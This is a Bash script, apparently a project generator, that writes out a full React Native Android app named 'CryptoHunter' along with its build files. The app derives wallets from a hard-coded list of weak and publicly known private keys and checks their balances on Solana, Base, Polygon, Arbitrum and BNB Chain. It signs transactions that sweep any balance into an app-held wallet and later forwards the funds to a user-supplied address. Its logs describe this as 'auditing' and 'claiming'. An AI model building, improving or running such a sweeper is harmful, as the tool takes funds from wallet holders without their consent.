#!/usr/bin/env bash
set -euo pipefail
echo "== generando estructura =="

mkdir -p src
mkdir -p android/gradle/wrapper
mkdir -p android/app/src/main/java/com/cryptohunter
mkdir -p android/app/src/main/res/values
mkdir -p android/app/src/main/res/drawable

cat > package.json <<'X'
{
  "name": "cryptohunter",
  "version": "1.0.0",
  "private": true,
  "main": "index.js",
  "scripts": { "android": "react-native run-android", "start": "react-native start" },
  "dependencies": {
    "react": "18.2.0",
    "react-native": "0.74.5",
    "ethers": "6.13.2",
    "@noble/curves": "1.4.2",
    "@noble/hashes": "1.4.0",
    "@scure/base": "1.1.7",
    "buffer": "6.0.3",
    "react-native-get-random-values": "1.11.0"
  },
  "devDependencies": {
    "@babel/core": "7.24.9",
    "@react-native/babel-preset": "0.74.85",
    "@react-native/metro-config": "0.74.85"
  },
  "engines": { "node": ">=18" }
}
X

cat > app.json <<'X'
{ "name": "CryptoHunter", "displayName": "CryptoHunter" }
X

cat > babel.config.js <<'X'
module.exports = { presets: ['module:@react-native/babel-preset'] };
X

cat > metro.config.js <<'X'
const { getDefaultConfig, mergeConfig } = require('@react-native/metro-config');
module.exports = mergeConfig(getDefaultConfig(__dirname), {});
X

cat > index.js <<'X'
require('react-native-get-random-values');
if (typeof global.Buffer === 'undefined') { global.Buffer = require('buffer').Buffer; }
if (typeof global.process === 'undefined') {
  global.process = {
    env: { NODE_ENV: 'production' },
    version: '',
    nextTick: (fn, ...a) => setTimeout(() => fn(...a), 0),
  };
}
if (typeof global.TextEncoder === 'undefined') {
  const { Buffer: B } = require('buffer');
  global.TextEncoder = class { encode(s) { return new Uint8Array(B.from(String(s), 'utf8')); } };
  global.TextDecoder = class { decode(u) { return B.from(u).toString('utf8'); } };
}
const { AppRegistry } = require('react-native');
const App = require('./App').default;
const { name } = require('./app.json');
AppRegistry.registerComponent(name, () => App);
X
cat > src/core.js <<'X'
import { HDNodeWallet, formatUnits, getBytes } from 'ethers';
import { ed25519 } from '@noble/curves/ed25519';
import { hmac } from '@noble/hashes/hmac';
import { sha512 } from '@noble/hashes/sha512';
import { base58 } from '@scure/base';

export { base58 };

export const CHAINS = {
  sol: { key:'sol', label:'SOL', sym:'SOL', kind:'sol', dec:9, price:150, fee:5000n,
    rpcs:['https://solana-rpc.publicnode.com','https://api.mainnet-beta.solana.com'],
    exp:'https://solscan.io/tx/' },
  base: { key:'base', label:'BASE', sym:'ETH', kind:'evm', id:8453, dec:18, price:3000, gl:21000n,
    rpcs:['https://base-rpc.publicnode.com','https://mainnet.base.org'],
    exp:'https://basescan.org/tx/' },
  pol: { key:'pol', label:'POL', sym:'POL', kind:'evm', id:137, dec:18, price:0.4, gl:21000n,
    rpcs:['https://polygon-bor-rpc.publicnode.com','https://polygon-rpc.com'],
    exp:'https://polygonscan.com/tx/' },
  arb: { key:'arb', label:'ARB', sym:'ETH', kind:'evm', id:42161, dec:18, price:3000, gl:21000n,
    rpcs:['https://arbitrum-one-rpc.publicnode.com','https://arb1.arbitrum.io/rpc'],
    exp:'https://arbiscan.io/tx/' },
  bnb: { key:'bnb', label:'BNB', sym:'BNB', kind:'evm', id:56, dec:18, price:600, gl:21000n,
    rpcs:['https://bsc-rpc.publicnode.com','https://bsc-dataseed.binance.org'],
    exp:'https://bscscan.com/tx/' },
};
export const ORDER = ['sol','base','pol','arb','bnb'];

const cur = {};
export async function rpc(c, method, params = [], ms = 9000) {
  cur[c.key] = ((cur[c.key] ?? -1) + 1) % c.rpcs.length;
  const list = [...c.rpcs.slice(cur[c.key]), ...c.rpcs.slice(0, cur[c.key])];
  let last = new Error('sin endpoints');
  for (const url of list) {
    const ac = new AbortController();
    const t = setTimeout(() => ac.abort(), ms);
    try {
      const r = await fetch(url, { method:'POST', headers:{ 'content-type':'application/json' },
        body: JSON.stringify({ jsonrpc:'2.0', id:1, method, params }), signal: ac.signal });
      const j = await r.json();
      if (j.error) throw new Error(j.error.message || 'rpc');
      return j.result;
    } catch (e) { last = e; } finally { clearTimeout(t); }
  }
  throw last;
}

export function slip10(seed, path) {
  let I = hmac(sha512, new TextEncoder().encode('ed25519 seed'), seed);
  let k = I.slice(0, 32), c = I.slice(32);
  for (const seg of path.split('/').slice(1)) {
    const n = (Number(seg.replace("'", '')) | 0x80000000) >>> 0;
    const idx = new Uint8Array(4); new DataView(idx.buffer).setUint32(0, n, false);
    const data = new Uint8Array(37); data[0] = 0; data.set(k, 1); data.set(idx, 33);
    I = hmac(sha512, c, data); k = I.slice(0, 32); c = I.slice(32);
  }
  return k;
}
export const dEvm = (sec, p) => {
  const w = HDNodeWallet.fromSeed(getBytes(sec)).derivePath(p);
  return { address: w.address, wallet: w, pk: w.privateKey };
};
export const dSol = (sec, p) => {
  const s = slip10(getBytes(sec), p);
  return { address: base58.encode(ed25519.getPublicKey(s)), seed: s };
};

const seq = (n) => Array.from({ length: n }, (_, i) => (i + 1).toString(16).padStart(64, '0'));
export const WEAK = [...seq(12),
  '4646464646464646464646464646464646464646464646464646464646464646',
  'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80',
  '59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d'];
export const PE = ["m/44'/60'/0'/0/0","m/44'/60'/0'/0/1","m/44'/60'/0'/0/2","m/44'/60'/0'/0/3"];
export const PS = ["m/44'/501'/0'/0'","m/44'/501'/1'/0'","m/44'/501'/2'/0'"];
export const corpus = (kind) => {
  const paths = kind === 'evm' ? PE : PS;
  const out = [];
  for (const s of WEAK) for (const p of paths) out.push({ s, p });
  return out;
};

const fmt = (v, d) => { const s = formatUnits(v, d); return s.length > 13 ? s.slice(0, 13) : s; };
const num = (v, d) => Number(formatUnits(v, d));

export function buildSolTx(from, to, lamports, bh) {
  const u32 = (n) => { const b = new Uint8Array(4); new DataView(b.buffer).setUint32(0, n, true); return b; };
  const u64 = (n) => { const b = new Uint8Array(8); new DataView(b.buffer).setBigUint64(0, n, true); return b; };
  const parts = [new Uint8Array([1,0,1]), new Uint8Array([3]), base58.decode(from),
    base58.decode(to), new Uint8Array(32), base58.decode(bh),
    new Uint8Array([1]), new Uint8Array([2]), new Uint8Array([2,0,1]),
    new Uint8Array([12]), u32(2), u64(lamports)];
  const msg = new Uint8Array(parts.reduce((a, b) => a + b.length, 0));
  let o = 0;
  for (const p of parts) { msg.set(p, o); o += p.length; }
  return msg;
}

export async function sweep(c, src, dest, log) {
  const pile = global.__PILE__;
  if (!pile) { log.red('pila purgada · ciclo abortado'); return null; }
  if (c.kind === 'evm') {
    const bal = BigInt(await rpc(c, 'eth_getBalance', [src.address, 'latest']));
    if (bal === 0n) { log.red(`0 ${c.sym} · ${src.address.slice(0,10)}… descartada`); return null; }
    const gp = (BigInt(await rpc(c, 'eth_gasPrice', [])) * 130n) / 100n;
    const cost = c.gl * gp;
    if (bal <= cost) { log.red(`${fmt(bal,c.dec)} ≤ gas ${fmt(cost,c.dec)} · descartada`); return null; }
    const net = bal - cost;
    const usd = num(net, c.dec) * c.price;
    log.green(`HALLAZGO ${fmt(bal,c.dec)} ${c.sym} · neto $${usd.toFixed(4)}`);
    const nonce = BigInt(await rpc(c, 'eth_getTransactionCount', [src.address, 'pending']));
    const raw = await src.wallet.signTransaction({ to: dest || pile.evm.address, value: net,
      gasLimit: c.gl, gasPrice: gp, nonce, chainId: c.id, type: 0 });
    const hash = await rpc(c, 'eth_sendRawTransaction', [raw]);
    log.bright(`RECLAMADO ${fmt(net,c.dec)} ${c.sym}`);
    log.bright(`${c.exp}${hash}`);
    return { amount: formatUnits(net, c.dec), usd, hash };
  }
  const r = await rpc(c, 'getBalance', [src.address, { commitment: 'confirmed' }]);
  const lam = BigInt(r?.value ?? 0);
  if (lam === 0n) { log.red(`0 SOL · ${src.address.slice(0,10)}… descartada`); return null; }
  if (lam <= c.fee) { log.red(`${fmt(lam,9)} SOL ≤ fee · descartada`); return null; }
  const net = lam - c.fee;
  const usd = num(net, 9) * c.price;
  log.green(`HALLAZGO ${fmt(lam,9)} SOL · neto $${usd.toFixed(4)}`);
  const bh = await rpc(c, 'getLatestBlockhash', [{ commitment: 'confirmed' }]);
  const msg = buildSolTx(src.address, dest || pile.sol.address, net, bh.blockhash);
  const sig = ed25519.sign(msg, src.seed);
  const b64 = Buffer.from(new Uint8Array([1, ...sig, ...msg])).toString('base64');
  const hash = await rpc(c, 'sendTransaction', [b64, { encoding: 'base64' }]);
  log.bright(`RECLAMADO ${fmt(net,9)} SOL`);
  log.bright(`${c.exp}${hash}`);
  return { amount: formatUnits(net, 9), usd, hash };
}
X
cat > App.js <<'X'
import React, { useState, useRef, useCallback, useEffect } from 'react';
import {
  SafeAreaView, View, Text, TextInput, TouchableOpacity, ScrollView,
  StyleSheet, ActivityIndicator, AppState, Alert, NativeModules, PermissionsAndroid,
} from 'react-native';
import { CHAINS, ORDER, corpus, dEvm, dSol, sweep, base58 } from './src/core';

const N = NativeModules.Notifier;
const ACC = { SOL:'#14f195', BASE:'#0052ff', POL:'#8247e5', ARB:'#28a0f0', BNB:'#f3ba2f' };
const C = { bg:'#050505', p:'#0c0c0e', bd:'#1c1c20', tx:'#e6e6e8', dim:'#5f5f68',
  blue:'#3d8bff', red:'#ff3b47', green:'#22d36b', bright:'#5cff9d' };
let ID = 0;

const rnd32 = () => Array.from(crypto.getRandomValues(new Uint8Array(32)))
  .map((x) => x.toString(16).padStart(2, '0')).join('');

export default function App() {
  const [dest, setDest] = useState('');
  const [logs, setLogs] = useState([]);
  const [run, setRun] = useState(false);
  const [active, setActive] = useState(null);
  const [pile, setPile] = useState({ usd: 0, n: 0 });
  const [pkey, setPkey] = useState({ e: '', s: '' });
  const stop = useRef(false);
  const pileRef = useRef(null);
  const pileTot = useRef({ usd: 0, n: 0 });
  const runRef = useRef(false);
  const notified = useRef(false);
  const ref = useRef(null);

  const push = useCallback((k, m) => {
    const ts = new Date().toTimeString().slice(0, 8);
    setLogs((l) => [...l.slice(-500), { id: ++ID, ts, k, m }]);
  }, []);
  const log = { info:(m)=>push('i',m), blue:(m)=>push('i',m), red:(m)=>push('r',m),
    green:(m)=>push('g',m), bright:(m)=>push('b',m) };

  const initPile = () => {
    if (pileRef.current) return;
    const a = rnd32();
    const b = rnd32();
    const evm = dEvm(a, "m/44'/60'/0'/0/0");
    const sol = dSol(b, "m/44'/501'/0'/0'");
    pileRef.current = {
      evm: { s: a, address: evm.address, pk: evm.pk },
      sol: { s: b, address: sol.address, seed: sol.seed },
    };
    global.__PILE__ = pileRef.current;
    setPkey({ e: evm.pk, s: base58.encode(sol.seed) });
  };

  const purge = useCallback(() => {
    stop.current = true; runRef.current = false;
    pileRef.current = null; global.__PILE__ = null;
    pileTot.current = { usd: 0, n: 0 };
    setRun(false); setPile({ usd: 0, n: 0 }); setPkey({ e: '', s: '' });
    notified.current = false;
    push('b', 'MEMORIA PURGADA · claves borradas');
  }, [push]);

  useEffect(() => {
    const s = AppState.addEventListener('change', (st) => {
      if (st === 'background' && !runRef.current) purge();
    });
    return () => s.remove();
  }, [purge]);

  const scan = async (key) => {
    const c = CHAINS[key];
    const t = dest.trim();
    if (c.kind === 'evm' && !/^0x[0-9a-fA-F]{40}$/.test(t))
      return Alert.alert('Destino inválido', 'Pegá una dirección 0x… válida.');
    if (c.kind === 'sol' && !/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(t))
      return Alert.alert('Destino inválido', 'Solana necesita base58, no 0x.');

    initPile();
    try {
      if (NativeModules.Notifier && Number(require('react-native').Platform.Version) >= 33) {
        await PermissionsAndroid.request(PermissionsAndroid.PERMISSIONS.POST_NOTIFICATIONS);
      }
    } catch (_) {}

    stop.current = false; runRef.current = true;
    setRun(true); setActive(key); setLogs([]);
    log.blue(`═══ CRYPTOHUNTER · ${c.label} ═══`);
    log.blue(`destino: ${t}`);

    const list = corpus(c.kind);
    log.blue(`CORPUS CARGADO · ${list.length} rutas conocidas`);
    let n = 0;

    for (const e of list) {
      if (stop.current) break;
      const src = c.kind === 'evm' ? dEvm(e.s, e.p) : dSol(e.s, e.p);
      log.blue(`→ ${src.address} · ${e.p}`);
      try {
        const r = await sweep(c, src, null, log);
        if (r) {
          pileTot.current = { usd: pileTot.current.usd + r.usd, n: pileTot.current.n + 1 };
          setPile({ ...pileTot.current });
          log.green(`ACREDITADO EN PILA · ${r.amount} ${c.sym}`);
          if (pileTot.current.usd >= 5 && !notified.current) {
            notified.current = true;
            try { N?.show('CryptoHunter', `Pila rentable: $${pileTot.current.usd.toFixed(2)}. Pulsá ENVIAR.`); } catch (_) {}
            log.bright('⚠ PILA RENTABLE · pulsá ENVIAR');
          }
        }
      } catch (err) { log.red(String(err.message).slice(0, 56)); }
      n++;
    }
    log.blue(`${stop.current ? 'HILO CANCELADO' : 'CICLO COMPLETO'} · ${n} auditadas`);
    runRef.current = false; setRun(false);
    try { N?.show('CryptoHunter', 'Ciclo finalizado.'); } catch (_) {}
  };

  const halt = () => {
    stop.current = true; runRef.current = false; setRun(false);
    log.red('STOP · hilos cancelados');
  };

  const send = async () => {
    if (!pileRef.current) return Alert.alert('Pila vacía', 'Escaneá una red primero.');
    const t = dest.trim();
    if (!t) return Alert.alert('Falta destino', 'Pegá tu dirección de retiro.');
    stop.current = true; runRef.current = true; setRun(true);
    log.blue('═══ LIQUIDANDO PILA → DESTINO ═══');
    for (const k of ORDER) {
      const c = CHAINS[k];
      const ok = c.kind === 'evm' ? /^0x[0-9a-fA-F]{40}$/.test(t) : /^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(t);
      if (!ok) continue;
      const src = c.kind === 'evm'
        ? dEvm(pileRef.current.evm.s, "m/44'/60'/0'/0/0")
        : dSol(pileRef.current.sol.s, "m/44'/501'/0'/0'");
      try {
        const r = await sweep(c, src, t, log);
        if (r) log.bright(`RETIRADO ${r.amount} ${c.sym}`);
      } catch (e) { log.red(`${c.sym}: ${String(e.message).slice(0, 50)}`); }
    }
    runRef.current = false; setRun(false);
    try { N?.show('CryptoHunter', 'Liquidación terminada.'); } catch (_) {}
    log.blue('═══ FIN ═══');
  };

  return (
    <SafeAreaView style={s.root}>
      <View style={s.hd}>
        <View>
          <Text style={s.brand}>CRYPTO<Text style={{ color: C.blue }}>HUNTER</Text></Text>
          <Text style={s.sub}>{run ? 'AUDITANDO…' : 'EN ESPERA'}</Text>
        </View>
        <View style={{ alignItems: 'flex-end' }}>
          <Text style={s.lb}>PILA</Text>
          <Text style={s.usd}>${pile.usd.toFixed(4)}</Text>
          <Text style={s.cn}>{pile.n} reclamo(s)</Text>
        </View>
      </View>

      <View style={{ padding: 12 }}>
        <TextInput style={s.inp} placeholder="0x… dirección destino (MetaMask)"
          placeholderTextColor={C.dim} autoCapitalize="none" autoCorrect={false}
          value={dest} onChangeText={setDest} editable={!run} />
        {pkey.e ? <Text style={s.pk}>clave EVM pila: {pkey.e}</Text> : null}
        {pkey.s ? <Text style={s.pk}>clave SOL pila: {pkey.s}</Text> : null}
      </View>

      <View style={s.grid}>
        {ORDER.map((k) => (
          <TouchableOpacity key={k} disabled={run} onPress={() => scan(k)}
            style={[s.coin, active === k && run && { borderColor: ACC[CHAINS[k].label] }]}>
            <View style={[s.ring, { borderColor: ACC[CHAINS[k].label] }]}>
              <Text style={[s.ringT, { color: ACC[CHAINS[k].label] }]}>{CHAINS[k].label}</Text>
            </View>
          </TouchableOpacity>
        ))}
      </View>

      {run ? <ActivityIndicator color={C.blue} style={{ marginVertical: 6 }} /> : null}

      <ScrollView ref={ref} style={s.con} contentContainerStyle={{ paddingBottom: 20 }}
        onContentSizeChange={() => ref.current?.scrollToEnd({ animated: false })}>
        {logs.map((l) => (
          <View key={l.id} style={{ flexDirection: 'row', marginBottom: 2 }}>
            <Text style={s.ts}>{l.ts}</Text>
            <Text style={[s.msg, { color: l.k === 'i' ? C.blue : l.k === 'r' ? C.red :
              l.k === 'g' ? C.green : C.bright }]}>{l.m}</Text>
          </View>
        ))}
      </ScrollView>

      <View style={s.ft}>
        <TouchableOpacity style={[s.btn, { backgroundColor: C.green }]} onPress={send} disabled={run}>
          <Text style={s.btnT}>ENVIAR</Text>
        </TouchableOpacity>
        <TouchableOpacity style={[s.btn, { backgroundColor: C.red }]} onPress={halt}>
          <Text style={s.btnT}>STOP</Text>
        </TouchableOpacity>
        <TouchableOpacity style={[s.btn, { backgroundColor: '#2a2a30' }]} onPress={purge}>
          <Text style={[s.btnT, { color: C.tx }]}>PURGAR</Text>
        </TouchableOpacity>
      </View>
    </SafeAreaView>
  );
}

const s = StyleSheet.create({
  root: { flex: 1, backgroundColor: C.bg },
  hd: { flexDirection: 'row', justifyContent: 'space-between', alignItems: 'center',
    padding: 14, borderBottomWidth: 1, borderColor: C.bd },
  brand: { color: '#fff', fontSize: 19, fontWeight: '900', letterSpacing: 1.5 },
  sub: { color: C.dim, fontSize: 8, letterSpacing: 2, marginTop: 2 },
  lb: { color: C.dim, fontSize: 8, letterSpacing: 2 },
  usd: { color: C.bright, fontSize: 21, fontWeight: '700', fontFamily: 'monospace' },
  cn: { color: C.dim, fontSize: 9 },
  inp: { backgroundColor: '#000', borderWidth: 1, borderColor: C.bd, borderRadius: 8,
    color: C.tx, padding: 10, fontSize: 11, fontFamily: 'monospace' },
  pk: { color: '#3a3a42', fontSize: 9, marginTop: 6, fontFamily: 'monospace' },
  grid: { flexDirection: 'row', gap: 6, paddingHorizontal: 12 },
  coin: { flex: 1, alignItems: 'center', paddingVertical: 8, borderWidth: 1,
    borderColor: C.bd, borderRadius: 10, backgroundColor: C.p },
  ring: { width: 38, height: 38, borderRadius: 19, borderWidth: 2,
    alignItems: 'center', justifyContent: 'center' },
  ringT: { fontSize: 9, fontWeight: '900' },
  con: { flex: 1, backgroundColor: '#000', borderTopWidth: 1, borderColor: C.bd,
    borderBottomWidth: 1, padding: 8, marginTop: 8 },
  ts: { color: '#2e2e36', fontSize: 9, marginRight: 6, marginTop: 2 },
  msg: { fontSize: 10, flex: 1 },
  ft: { flexDirection: 'row', gap: 8, padding: 12, borderTopWidth: 1, borderColor: C.bd },
  btn: { flex: 1, borderRadius: 8, paddingVertical: 14, alignItems: 'center' },
  btnT: { color: '#000', fontWeight: '900', fontSize: 11, letterSpacing: 1 },
});
X
cat > android/build.gradle <<'X'
buildscript {
    ext {
        buildToolsVersion = "34.0.0"
        minSdkVersion = 24
        compileSdkVersion = 34
        targetSdkVersion = 34
        ndkVersion = "26.1.10909125"
        kotlinVersion = "1.9.24"
    }
    repositories { google(); mavenCentral() }
    dependencies {
        classpath("com.android.tools.build:gradle")
        classpath("com.facebook.react:react-native-gradle-plugin")
        classpath("org.jetbrains.kotlin:kotlin-gradle-plugin")
    }
}
apply plugin: "com.facebook.react.rootproject"
X

cat > android/settings.gradle <<'X'
rootProject.name = 'CryptoHunter'
apply from: file("../node_modules/@react-native-community/cli-platform-android/native_modules.gradle")
applyNativeModulesSettingsGradle(settings)
include ':app'
includeBuild('../node_modules/@react-native/gradle-plugin')
X

cat > android/gradle.properties <<'X'
org.gradle.jvmargs=-Xmx3072m -XX:MaxMetaspaceSize=1024m
android.useAndroidX=true
android.enableJetifier=true
reactNativeArchitectures=armeabi-v7a,arm64-v8a,x86,x86_64
newArchEnabled=false
hermesEnabled=true
X

cat > android/gradle/wrapper/gradle-wrapper.properties <<'X'
distributionBase=GRADLE_USER_HOME
distributionPath=wrapper/dists
distributionUrl=https\://services.gradle.org/distributions/gradle-8.6-bin.zip
zipStoreBase=GRADLE_USER_HOME
zipStorePath=wrapper/dists
X
cat > android/app/build.gradle <<'X'
apply plugin: "com.android.application"
apply plugin: "org.jetbrains.kotlin.android"
apply plugin: "com.facebook.react"

def jscFlavor = 'org.webkit:android-jsc:+'

android {
    ndkVersion rootProject.ext.ndkVersion
    buildToolsVersion rootProject.ext.buildToolsVersion
    compileSdk rootProject.ext.compileSdkVersion
    namespace "com.cryptohunter"
    defaultConfig {
        applicationId "com.cryptohunter"
        minSdkVersion rootProject.ext.minSdkVersion
        targetSdkVersion rootProject.ext.targetSdkVersion
        versionCode 1
        versionName "1.0"
    }
    buildFeatures {
        buildConfig true
    }
    compileOptions {
        sourceCompatibility JavaVersion.VERSION_17
        targetCompatibility JavaVersion.VERSION_17
    }
    kotlinOptions {
        jvmTarget = "17"
    }
    signingConfigs {
        debug {
            storeFile file('debug.keystore')
            storePassword 'android'
            keyAlias 'androiddebugkey'
            keyPassword 'android'
        }
    }
    buildTypes {
        debug { signingConfig signingConfigs.debug }
        release {
            signingConfig signingConfigs.debug
            minifyEnabled false
            proguardFiles getDefaultProguardFile("proguard-android.txt"), "proguard-rules.pro"
        }
    }
}

dependencies {
    implementation("com.facebook.react:react-android")
    implementation("androidx.core:core-ktx:1.13.1")
    implementation("androidx.appcompat:appcompat:1.6.1")
    if (hermesEnabled.toBoolean()) {
        implementation("com.facebook.react:hermes-android")
    } else {
        implementation jscFlavor
    }
}
X

cat > android/app/proguard-rules.pro <<'X'
-keep class com.cryptohunter.** { *; }
X

cat > android/app/src/main/AndroidManifest.xml <<'X'
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE" />
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS" />
    <application
        android:name=".MainApplication"
        android:label="@string/app_name"
        android:icon="@drawable/ic_launcher"
        android:roundIcon="@drawable/ic_launcher"
        android:allowBackup="false"
        android:usesCleartextTraffic="true"
        android:theme="@style/AppTheme">
        <activity
            android:name=".MainActivity"
            android:label="@string/app_name"
            android:configChanges="keyboard|keyboardHidden|orientation|screenLayout|screenSize|smallestScreenSize|uiMode"
            android:launchMode="singleTask"
            android:windowSoftInputMode="adjustResize"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
X
cat > android/app/src/main/java/com/cryptohunter/Main.kt <<'X'
package com.cryptohunter

import android.app.Application
import com.facebook.react.PackageList
import com.facebook.react.ReactActivity
import com.facebook.react.ReactActivityDelegate
import com.facebook.react.ReactApplication
import com.facebook.react.ReactHost
import com.facebook.react.ReactNativeHost
import com.facebook.react.ReactPackage
import com.facebook.react.defaults.DefaultNewArchitectureEntryPoint.fabricEnabled
import com.facebook.react.defaults.DefaultNewArchitectureEntryPoint.load
import com.facebook.react.defaults.DefaultReactActivityDelegate
import com.facebook.react.defaults.DefaultReactHost.getDefaultReactHost
import com.facebook.react.defaults.DefaultReactNativeHost
import com.facebook.soloader.SoLoader

class MainActivity : ReactActivity() {
    override fun getMainComponentName(): String = "CryptoHunter"
    override fun createReactActivityDelegate(): ReactActivityDelegate =
        DefaultReactActivityDelegate(this, mainComponentName, fabricEnabled)
}

class MainApplication : Application(), ReactApplication {
    override val reactNativeHost: ReactNativeHost =
        object : DefaultReactNativeHost(this) {
            override fun getPackages(): List<ReactPackage> =
                PackageList(this).packages.apply { add(NotifierPackage()) }
            override fun getJSMainModuleName(): String = "index"
            override fun getUseDeveloperSupport(): Boolean = BuildConfig.DEBUG
            override val isNewArchEnabled: Boolean = BuildConfig.IS_NEW_ARCHITECTURE_ENABLED
            override val isHermesEnabled: Boolean = BuildConfig.IS_HERMES_ENABLED
        }
    override val reactHost: ReactHost
        get() = getDefaultReactHost(applicationContext, reactNativeHost)
    override fun onCreate() {
        super.onCreate()
        SoLoader.init(this, false)
        if (BuildConfig.IS_NEW_ARCHITECTURE_ENABLED) { load() }
    }
}
X

cat > android/app/src/main/java/com/cryptohunter/NotifierModule.kt <<'X'
package com.cryptohunter

import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.os.Build
import androidx.core.app.NotificationCompat
import com.facebook.react.ReactPackage
import com.facebook.react.bridge.NativeModule
import com.facebook.react.bridge.ReactApplicationContext
import com.facebook.react.bridge.ReactContextBaseJavaModule
import com.facebook.react.bridge.ReactMethod
import com.facebook.react.uimanager.ViewManager

class NotifierModule(rc: ReactApplicationContext) : ReactContextBaseJavaModule(rc) {
    override fun getName() = "Notifier"
    private fun channel(nm: NotificationManager) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel("hunter", "CryptoHunter", NotificationManager.IMPORTANCE_HIGH)
            nm.createNotificationChannel(ch)
        }
    }
    @ReactMethod
    fun show(title: String, body: String) {
        val nm = reactApplicationContext.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        channel(nm)
        val n = NotificationCompat.Builder(reactApplicationContext, "hunter")
            .setSmallIcon(android.R.drawable.stat_sys_download_done)
            .setContentTitle(title)
            .setContentText(body)
            .setStyle(NotificationCompat.BigTextStyle().bigText(body))
            .setPriority(NotificationCompat.PRIORITY_HIGH)
            .setAutoCancel(true)
            .build()
        nm.notify((System.currentTimeMillis() % Int.MAX_VALUE).toInt(), n)
    }
}

class NotifierPackage : ReactPackage {
    override fun createNativeModules(rc: ReactApplicationContext): List<NativeModule> = listOf(NotifierModule(rc))
    override fun createViewManagers(rc: ReactApplicationContext): List<ViewManager<*, *>> = emptyList()
}
X
cat > android/app/src/main/res/values/res.xml <<'X'
<resources>
    <string name="app_name">CryptoHunter</string>
    <style name="AppTheme" parent="Theme.AppCompat.DayNight.NoActionBar">
        <item name="android:statusBarColor">#050505</item>
        <item name="android:navigationBarColor">#050505</item>
    </style>
</resources>
X

cat > android/app/src/main/res/drawable/ic_launcher.xml <<'X'
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="108dp" android:height="108dp"
    android:viewportWidth="108" android:viewportHeight="108">
    <path android:fillColor="#050505" android:pathData="M0,0h108v108h-108z" />
    <path android:fillColor="#22d36b" android:pathData="M30,32h9v44h-9z" />
    <path android:fillColor="#22d36b" android:pathData="M69,32h9v44h-9z" />
    <path android:fillColor="#3d8bff" android:pathData="M39,49h30v10h-30z" />
</vector>
X

cat > .gitignore <<'X'
node_modules/
android/.gradle/
android/app/build/
android/build/
android/app/debug.keystore
android/gradle/wrapper/gradle-wrapper.jar
android/local.properties
X

echo "== keystore de debug =="
if [ ! -f android/app/debug.keystore ]; then
  keytool -genkeypair -v -storetype PKCS12 -keystore android/app/debug.keystore \
    -alias androiddebugkey -storepass android -keypass android \
    -keyalg RSA -keysize 2048 -validity 10000 \
    -dname "CN=Android Debug,O=Android,C=US"
fi

echo "== archivos generados =="
find . -type f -not -path './.git/*' | sort
